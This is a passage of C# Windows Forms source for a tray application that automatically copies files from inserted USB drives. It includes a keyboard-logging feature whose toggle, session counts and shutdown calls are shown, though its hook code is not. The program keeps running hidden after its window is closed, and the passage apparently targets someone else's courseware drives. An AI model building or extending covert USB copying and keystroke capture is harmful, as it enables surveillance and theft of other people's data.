                    Directory.CreateDirectory(userDir);
                }
                return userDir;
            }
        }

        public void SetMonitoringStatus(bool isMonitoring)
        {
            if (btnStart.InvokeRequired)
            {
                btnStart.Invoke(new Action<bool>(SetMonitoringStatus), isMonitoring);
                return;
            }

            _isMonitoringCurrently = isMonitoring;
            _badgePulse = 0f;
            btnStart.Enabled = !isMonitoring;
            btnStop.Enabled = isMonitoring;

            if (isMonitoring)
            {
                lblStatus.Text = "● 正在实时监控";
                lblStatus.ForeColor = ColorTranslator.FromHtml("#03543F");
                pnlStatusBadge.BackColor = Color.Transparent;
            }
            else
            {
                lblStatus.Text = "○ 监控已停止";
                lblStatus.ForeColor = ColorTranslator.FromHtml("#64748B");
                pnlStatusBadge.BackColor = Color.Transparent;
            }
            pnlStatusBadge.Invalidate();
        }

        public void UpdateAutoStartStatus(bool isEnabled)
        {
            if (chkAutoStart.InvokeRequired)
            {
                chkAutoStart.Invoke(new Action<bool>(UpdateAutoStartStatus), isEnabled);
                return;
            }
            
            chkAutoStart.Checked = isEnabled;
        }

        public void ShowProgress(bool show)
        {
            if (progressBar.InvokeRequired)
            {
                progressBar.Invoke(new Action<bool>(ShowProgress), show);
                return;
            }

            progressBar.Visible = show;
        }

        public void ShowNotification(string title, string message)
        {
            appContext?.ShowNotification(title, message);
        }

        private void LoadAutoStartStatus()
        {
            chkAutoStart.CheckedChanged -= ChkAutoStart_CheckedChanged;
            chkAutoStart.Checked = Properties.Settings.Default.AutoStart;
            chkAutoStart.CheckedChanged += ChkAutoStart_CheckedChanged;
        }

        // ── 键盘输入记录：开关与状态显示 ────────────────────────────────
        private void ChkKeyboardLogger_CheckedChanged(object sender, EventArgs e)
        {
            Properties.Settings.Default.KeyboardLoggerEnabled = chkKeyboardLogger.Checked;

            if (!chkKeyboardLogger.Checked)
            {
                // 关闭时立刻卸载钩子并结束所有正在进行的记录会话
                KeyboardLogger.EndAllSessions();
            }

            UpdateKeyboardStateLabel();
        }

        private void UpdateKeyboardStateLabel()
        {
            if (lblKeyboardState == null || lblKeyboardState.IsDisposed) return;

            if (!Properties.Settings.Default.KeyboardLoggerEnabled)
            {
                lblKeyboardState.Text = "记录已关闭";
                lblKeyboardState.ForeColor = ColorTranslator.FromHtml("#94A3B8");
                return;
            }

            int sessions = KeyboardLogger.SessionCount;
            if (sessions > 0)
            {
                DateTime? lastKey = KeyboardLogger.LastKeyTime;
                string lastKeyText = lastKey.HasValue
                    ? $" · 最近按键 {lastKey.Value:HH:mm:ss}"
                    : " · 尚无按键";
                lblKeyboardState.Text = $"● 记录中：{sessions} 台设备 · 累计 {KeyboardLogger.TotalKeyCount} 次按键{lastKeyText}";
                lblKeyboardState.ForeColor = ColorTranslator.FromHtml("#16A34A");
            }
            else
            {
                lblKeyboardState.Text = KeyboardLogger.HookThreadUnavailable
                    ? "⚠ 键盘钩子不可用（消息线程未运行）"
                    : "等待目标U盘接入…";
                lblKeyboardState.ForeColor = ColorTranslator.FromHtml("#64748B");
            }
        }

        private void InitKeyboardStateTimer()
        {
            keyboardStateTimer = new System.Windows.Forms.Timer();
            keyboardStateTimer.Interval = 1000;
            keyboardStateTimer.Tick += (s, e) =>
            {
                try { UpdateKeyboardStateLabel(); } catch { }
            };
            keyboardStateTimer.Start();
        }

        private void SaveSettings()
        {
            if (!string.IsNullOrEmpty(txtBackupPath.Text))
            {
                Properties.Settings.Default.BackupPath = txtBackupPath.Text;
            }
        }

        private void LoadSettings()
        {
            string savedPath = Properties.Settings.Default.BackupPath;
            if (!string.IsNullOrEmpty(savedPath))
            {
                txtBackupPath.Text = savedPath;
            }

            // 回填「仅备份09上课」选项（先摘除事件，避免回填时误写配置）
            chkCoursewareOnly.CheckedChanged -= ChkCoursewareOnly_CheckedChanged;
            chkCoursewareOnly.Checked = Properties.Settings.Default.CoursewareOnly;
            chkCoursewareOnly.CheckedChanged += ChkCoursewareOnly_CheckedChanged;
        }

        protected override void OnVisibleChanged(EventArgs e)
        {
            base.OnVisibleChanged(e);
            if (this.Visible)
            {
                RefreshHistoryView();
            }
        }

        private void MainForm_FormClosing(object sender, FormClosingEventArgs e)
        {
            if (isExiting) return;
            if (e.CloseReason == CloseReason.UserClosing)
            {
                e.Cancel = true;
                this.Hide();
                this.ShowInTaskbar = false;
                AddLog("主界面已隐藏至后台运行，再次打开程序可呼出界面");
            }
        }
    }

    public class BlocklistForm : Form
    {
        private ListBox lstBlocked;
        private Button btnRemove, btnClose;
        private DpiScaler dpiScaler;

        public BlocklistForm()
        {
            this.Text = "屏蔽管理";
            this.ClientSize = new Size(385, 300);
            this.StartPosition = FormStartPosition.CenterParent;
            this.FormBorderStyle = FormBorderStyle.FixedDialog;
            this.MaximizeBox = false;
            this.BackColor = ColorTranslator.FromHtml("#F8FAFC");
            this.Font = new Font("微软雅黑", 9f, FontStyle.Regular);

            Label lbl = new Label()
            {
                Text = "已屏蔽的 U 盘（选中后可解除屏蔽）:",
                Location = new Point(15, 15),
                Size = new Size(360, 20),
                Font = new Font("微软雅黑", 9.5f, FontStyle.Bold),
                ForeColor = ColorTranslator.FromHtml("#1E293B")
            };

            lstBlocked = new ListBox()
            {
                Location = new Point(15, 40),
                Size = new Size(355, 200),
                Font = new Font("微软雅黑", 9f),
                BackColor = Color.White,
                ForeColor = ColorTranslator.FromHtml("#1E293B"),
                BorderStyle = BorderStyle.FixedSingle
            };

            btnRemove = new RoundedButton()
            {
                Text = "解除屏蔽",
                Location = new Point(15, 255),
                Size = new Size(110, 32),
                BackColor = ColorTranslator.FromHtml("#DEF7EC"),
                ForeColor = ColorTranslator.FromHtml("#03543F"),
                HoverColor = ColorTranslator.FromHtml("#A7F3D0"),
                CornerRadius = 10,
                Font = new Font("微软雅黑", 9f, FontStyle.Bold),
                Cursor = Cursors.Hand
            };
            btnRemove.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#A7F3D0");
            btnRemove.Click += BtnRemove_Click;

            btnClose = new RoundedButton()
            {
                Text = "关闭",
                Location = new Point(260, 255),
                Size = new Size(110, 32),
                BackColor = ColorTranslator.FromHtml("#F1F5F9"),
                ForeColor = ColorTranslator.FromHtml("#475569"),
                HoverColor = ColorTranslator.FromHtml("#E2E8F0"),
                CornerRadius = 10,
                Font = new Font("微软雅黑", 9f),
                Cursor = Cursors.Hand
            };
            btnClose.FlatAppearance.BorderColor = ColorTranslator.FromHtml("#CBD5E1");
            btnClose.Click += (s, e) => this.Close();

            lbl.Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right;
            lstBlocked.Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Left | AnchorStyles.Right;
            btnRemove.Anchor = AnchorStyles.Bottom | AnchorStyles.Left;
            btnClose.Anchor = AnchorStyles.Bottom | AnchorStyles.Right;

            this.Controls.AddRange(new Control[] { lbl, lstBlocked, btnRemove, btnClose });
            dpiScaler = new DpiScaler(this);
            RefreshList();
        }

        protected override void OnHandleCreated(EventArgs e)
        {
            base.OnHandleCreated(e);
            float scale = DpiScaler.GetDpiScale(this);
            if (dpiScaler != null && (Math.Abs(scale - dpiScaler.CurrentScale) > 0.01f || Math.Abs(scale - 1.0f) > 0.01f))
            {
                dpiScaler.ApplyScale(scale);
            }
        }

        protected override void WndProc(ref Message m)
        {
            const int WM_DPICHANGED = 0x02E0;
            if (m.Msg == WM_DPICHANGED)
            {
                int newDpi = (short)(m.WParam.ToInt32() & 0xFFFF);
                if (newDpi > 0 && dpiScaler != null)
                {
                    if (m.LParam != IntPtr.Zero)
                    {
                        try
                        {
                            var rect = (DpiScaler.RECT)Marshal.PtrToStructure(m.LParam, typeof(DpiScaler.RECT));
                            this.SetBounds(rect.Left, rect.Top, rect.Right - rect.Left, rect.Bottom - rect.Top);
                        }
                        catch { }
                    }
                    dpiScaler.ApplyScale(newDpi / 96.0f);
                }
            }
            base.WndProc(ref m);
        }

        private void RefreshList()
        {
            lstBlocked.Items.Clear();
            foreach (var item in Properties.Settings.Default.GetBlockedList())
            {
                string display = item.Contains("|") ? item.Split(new char[] { '|' })[0] + $"（序列号: {item.Split(new char[] { '|' })[1]}）" : item;
                lstBlocked.Items.Add(new BlocklistItem(display, item));
            }
            if (lstBlocked.Items.Count == 0)
                lstBlocked.Items.Add(new BlocklistItem("（暂无屏蔽记录）", null));
        }

        private void BtnRemove_Click(object sender, EventArgs e)
        {
            var selected = lstBlocked.SelectedItem as BlocklistItem;
            if (selected == null || selected.UniqueId == null) return;

            Properties.Settings.Default.RemoveBlocked(selected.UniqueId);
            RefreshList();
        }

        private class BlocklistItem
        {
            public string Display { get; }
            public string UniqueId { get; }
            public BlocklistItem(string display, string uniqueId) { Display = display; UniqueId = uniqueId; }
            public override string ToString() => Display;
        }
    }

    public class ListViewItemComparer : System.Collections.IComparer
    {
        private readonly int _col;
        private readonly bool _asc;

        public ListViewItemComparer(int column, bool ascending)
        {
            _col = column;
            _asc = ascending;
        }

        public int Column => _col;
        public bool Ascending => _asc;

        public int Compare(object x, object y)
        {
            var itemX = x as ListViewItem;
            var itemY = y as ListViewItem;
            if (itemX == null && itemY == null) return 0;
            if (itemX == null) return _asc ? -1 : 1;
            if (itemY == null) return _asc ? 1 : -1;

            var recX = itemX.Tag as BackupRecord;
            var recY = itemY.Tag as BackupRecord;

            int result = 0;
            if (recX != null && recY != null)
            {
                switch (_col)
                {
                    case 0:
                        result = DateTime.Compare(recX.Timestamp, recY.Timestamp);
                        break;
                    case 1:
                        result = string.Compare(recX.DeviceDisplay, recY.DeviceDisplay, StringComparison.CurrentCultureIgnoreCase);
                        break;
                    case 2:
                        result = recX.FileCount.CompareTo(recY.FileCount);
                        break;
                    case 3:
                        result = string.Compare(recX.Status, recY.Status, StringComparison.CurrentCultureIgnoreCase);
                        break;
                    case 4:
                        result = string.Compare(recX.TargetFolder, recY.TargetFolder, StringComparison.CurrentCultureIgnoreCase);
                        break;
                    default:
                        result = 0;
                        break;
                }
            }
            else
            {
                string textX = _col < itemX.SubItems.Count ? itemX.SubItems[_col].Text : "";
                string textY = _col < itemY.SubItems.Count ? itemY.SubItems[_col].Text : "";

                if (_col == 0 && DateTime.TryParse(textX, out DateTime dtX) && DateTime.TryParse(textY, out DateTime dtY))
                {
                    result = DateTime.Compare(dtX, dtY);
                }
                else if (_col == 2)
                {
                    int numX = ExtractFirstNumber(textX);
                    int numY = ExtractFirstNumber(textY);
                    result = numX.CompareTo(numY);
                }
                else
                {
                    result = string.Compare(textX, textY, StringComparison.CurrentCultureIgnoreCase);
                }
            }

            return _asc ? result : -result;
        }

        private static int ExtractFirstNumber(string text)
        {
            if (string.IsNullOrEmpty(text)) return 0;
            int num = 0;
            bool found = false;
            for (int i = 0; i < text.Length; i++)
            {
                if (char.IsDigit(text[i]))
                {
                    num = num * 10 + (text[i] - '0');
                    found = true;
                }
                else if (found)
                {
                    break;
                }
            }
            return num;
        }
    }

    public static class Program
    {
#if WINDOWS
        [DllImport("shell32.dll", SetLastError = true)]
        private static extern int SetCurrentProcessExplicitAppUserModelID([MarshalAs(UnmanagedType.LPWStr)] string AppID);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool SetProcessDpiAwarenessContext(IntPtr dpiContext);

        [DllImport("shcore.dll", SetLastError = true)]
        private static extern int SetProcessDpiAwareness(int awareness);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool SetProcessDPIAware();

        [DllImport("user32.dll")]
        public static extern bool SetForegroundWindow(IntPtr hWnd);

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        public static extern IntPtr FindWindow(string lpClassName, string lpWindowName);

        [DllImport("user32.dll")]
        public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        private static readonly IntPtr DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2 = (IntPtr)(-4);
        private static readonly IntPtr DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE = (IntPtr)(-3);
#endif

        [STAThread]
        static void Main()
        {
            // 全局未捕获异常拦截与处理
            Application.SetUnhandledExceptionMode(UnhandledExceptionMode.CatchException);
            Application.ThreadException += (sender, e) =>
            {
                LogException("UI线程未捕获异常", e.Exception);
                MessageBox.Show($"程序发生错误：\n{e.Exception.Message}\n\n详细信息已记录至 crash.log", 
                    "获取Rick课件 - 运行异常", MessageBoxButtons.OK, MessageBoxIcon.Error);
            };

            AppDomain.CurrentDomain.UnhandledException += (sender, e) =>
            {
                var ex = e.ExceptionObject as Exception;
                LogException("非UI线程未捕获异常", ex);
                MessageBox.Show($"程序遇到未知严重错误：\n{ex?.Message}\n\n详细信息已记录至 crash.log", 
                    "获取Rick课件 - 崩溃拦截", MessageBoxButtons.OK, MessageBoxIcon.Error);
            };

            try
            {
                const string MutexName = "获取Rick课件_SingleInstance";
                const string EventName = "获取Rick课件_ShowWindow_Event";

                using (var mutex = new System.Threading.Mutex(true, MutexName, out bool createdNew))
                {
                    if (!createdNew)
                    {
                        // 二次运行：通知后台已有实例显示主界面并置顶
                        try
                        {
                            using (var showEvt = EventWaitHandle.OpenExisting(EventName))
                            {
                                showEvt.Set();
                            }
                        }
                        catch { }

#if WINDOWS
                        try
                        {
                            IntPtr hWnd = FindWindow(null, "获取Rick课件");
                            if (hWnd != IntPtr.Zero)
                            {
                                ShowWindow(hWnd, 9); // SW_RESTORE
                                SetForegroundWindow(hWnd);
                            }
                        }
                        catch { }
#endif
                        return;
                    }

                    EventWaitHandle showWindowEvent = null;
                    try
                    {
                        showWindowEvent = new EventWaitHandle(false, EventResetMode.AutoReset, EventName);
                    }
                    catch { }

#if WINDOWS
                    try
                    {
                        if (Environment.OSVersion.Platform == PlatformID.Win32NT)
                        {
                            SetCurrentProcessExplicitAppUserModelID("RS114514.GetRickCourseware");
                            EnsureStartMenuShortcut();

                            // 优先调用 Windows 10 (1703+) 原生 PerMonitorV2 DPI 感知 API
                            // 彻底禁用 DWM 双线性位图缩放拉伸，实现 4K 高分屏原生清晰字体渲染
                            bool dpiSet = false;
                            try
                            {
                                dpiSet = SetProcessDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2);
                                if (!dpiSet)
                                {
                                    dpiSet = SetProcessDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE);
                                }
                            }
                            catch { }

                            if (!dpiSet)
                            {
                                try
                                {
                                    // Windows 8.1+ Per-Monitor DPI Aware
                                    SetProcessDpiAwareness(2);
                                    dpiSet = true;
                                }
                                catch { }
                            }

                            if (!dpiSet)
                            {
                                try
                                {
                                    // Windows Vista / 7 System DPI Aware
                                    SetProcessDPIAware();
                                }
                                catch { }
                            }
                        }
                    }
                    catch { }
#endif

                    try
                    {
                        var method = typeof(Application).GetMethod("SetHighDpiMode",
                            System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
                        if (method != null)
                        {
                            var highDpiModeType = Type.GetType("System.Windows.Forms.HighDpiMode, System.Windows.Forms");
                            if (highDpiModeType != null)
                            {
                                object mode = null;
                                try { mode = Enum.Parse(highDpiModeType, "PerMonitorV2"); }
                                catch { }
                                if (mode == null)
                                {
                                    try { mode = Enum.Parse(highDpiModeType, "SystemAware"); } catch { }
                                }
                                if (mode != null)
                                {
                                    method.Invoke(null, new object[] { mode });
                                }
                            }
                        }
                    }
                    catch { }

                    Application.EnableVisualStyles();
                    Application.SetCompatibleTextRenderingDefault(false);
                    try
                    {
                        Application.Run(new USBAutoCopy(showWindowEvent));
                    }
                    finally
                    {
                        // 退出前卸载键盘钩子并结束全部记录会话，保证记录完整落盘
                        try
                        {
                            KeyboardLogger.EndAllSessions();
                        }
                        catch { }

                        if (showWindowEvent != null)
                        {
                            try { showWindowEvent.Dispose(); } catch { }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                LogException("Main函数致命启动异常", ex);
                MessageBox.Show($"程序启动失败：\n{ex.Message}\n\n详细错误已记录至 crash.log", 
                    "获取Rick课件 - 启动失败", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        public static void LogException(string tag, Exception ex)
        {
            if (ex == null) return;
            string logText = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] [{tag}] {ex.GetType().FullName}: {ex.Message}\r\n{ex.StackTrace}\r\n\r\n";

            // 1. 优先尝试写入程序当前目录
            try
            {
                string localLog = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "crash.log");
                File.AppendAllText(localLog, logText);
            }
            catch { }

            // 2. 尝试写入用户本地 AppData 目录
            try
            {
                string userDir = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                    "GetRickCourseware");
                if (!Directory.Exists(userDir))
                {
                    Directory.CreateDirectory(userDir);
                }
                string userLog = Path.Combine(userDir, "crash.log");
                File.AppendAllText(userLog, logText);
            }
            catch { }

            // 3. 尝试写入系统临时目录
            try
            {
                string tempLog = Path.Combine(Path.GetTempPath(), "RickCourseware_crash.log");
                File.AppendAllText(tempLog, logText);
            }
            catch { }
        }

#if WINDOWS
        private static void EnsureStartMenuShortcut()
        {
            try
            {
                string programs = Environment.GetFolderPath(Environment.SpecialFolder.Programs);
                if (string.IsNullOrEmpty(programs) || !Directory.Exists(programs)) return;

                string shortcutPath = Path.Combine(programs, "获取Rick课件.lnk");
                if (File.Exists(shortcutPath)) return;

                string exePath = Application.ExecutablePath;
                if (string.IsNullOrEmpty(exePath) || !File.Exists(exePath)) return;

                Type shellType = Type.GetTypeFromProgID("WScript.Shell");
                if (shellType != null)
                {
                    object shell = Activator.CreateInstance(shellType);
                    object shortcut = shellType.InvokeMember("CreateShortcut", System.Reflection.BindingFlags.InvokeMethod, null, shell, new object[] { shortcutPath });
                    if (shortcut != null)
                    {
                        Type scType = shortcut.GetType();
                        scType.InvokeMember("TargetPath", System.Reflection.BindingFlags.SetProperty, null, shortcut, new object[] { exePath });
                        scType.InvokeMember("WorkingDirectory", System.Reflection.BindingFlags.SetProperty, null, shortcut, new object[] { Path.GetDirectoryName(exePath) });
                        scType.InvokeMember("Description", System.Reflection.BindingFlags.SetProperty, null, shortcut, new object[] { "获取Rick课件 - 智能备份与同步系统" });
                        scType.InvokeMember("Save", System.Reflection.BindingFlags.InvokeMethod, null, shortcut, null);
                    }
                }
            }
            catch { }
        }
#endif
    }

    /// <summary>
    /// 自定义圆角扁平按钮：支持圆角绘制与悬停颜色渐变，
    /// 用于主界面/屏蔽管理等窗口，替代系统默认直角按钮。
    /// </summary>
    public class RoundedButton : Button
    {
        public int CornerRadius = 8;
        public Color HoverColor = Color.FromArgb(226, 232, 240);
        public float HoverBlend = 0f;
        public bool IsRounded = true;

        public RoundedButton()
        {
            SetStyle(ControlStyles.AllPaintingInWmPaint | ControlStyles.UserPaint |
                     ControlStyles.OptimizedDoubleBuffer | ControlStyles.ResizeRedraw, true);
            FlatStyle = FlatStyle.Flat;
            FlatAppearance.BorderSize = 0;
        }

        protected override void OnPaint(PaintEventArgs pe)
        {
            var g = pe.Graphics;
            g.SmoothingMode = SmoothingMode.AntiAlias;
            g.TextRenderingHint = System.Drawing.Text.TextRenderingHint.ClearTypeGridFit;

            Color baseColor = BackColor;
            Color bg = HoverBlend > 0.01f ? BlendColor(baseColor, HoverColor, HoverBlend) : baseColor;

            var rect = new Rectangle(0, 0, Width - 1, Height - 1);
            using (var path = CreateRoundRect(rect, CornerRadius))
            using (var brush = new SolidBrush(bg))
            {
                g.FillPath(brush, path);
                if (IsRounded)
                {
                    using (var pen = new Pen(BlendColor(baseColor, Color.Black, 0.12f), 1f))
                        g.DrawPath(pen, path);
                }
            }

            TextRenderer.DrawText(g, Text, Font, ClientRectangle, ForeColor,
                TextFormatFlags.HorizontalCenter | TextFormatFlags.VerticalCenter |
                TextFormatFlags.SingleLine | TextFormatFlags.NoPrefix);
        }

        internal static Color BlendColor(Color a, Color b, float t)
        {
            return Color.FromArgb(
                (int)(a.A + (b.A - a.A) * t),
                (int)(a.R + (b.R - a.R) * t),
                (int)(a.G + (b.G - a.G) * t),
                (int)(a.B + (b.B - a.B) * t));
        }

        internal static GraphicsPath CreateRoundRect(Rectangle r, int radius)
        {
            int d = radius * 2;
            var path = new GraphicsPath();
            if (d <= 0 || radius <= 0)
            {
                path.AddRectangle(r);
                path.CloseFigure();
                return path;
            }
            path.AddArc(r.X, r.Y, d, d, 180, 90);
            path.AddArc(r.Right - d, r.Y, d, d, 270, 90);
            path.AddArc(r.Right - d, r.Bottom - d, d, d, 0, 90);
            path.AddArc(r.X, r.Bottom - d, d, d, 90, 90);
            path.CloseFigure();
            return path;
        }
    }
}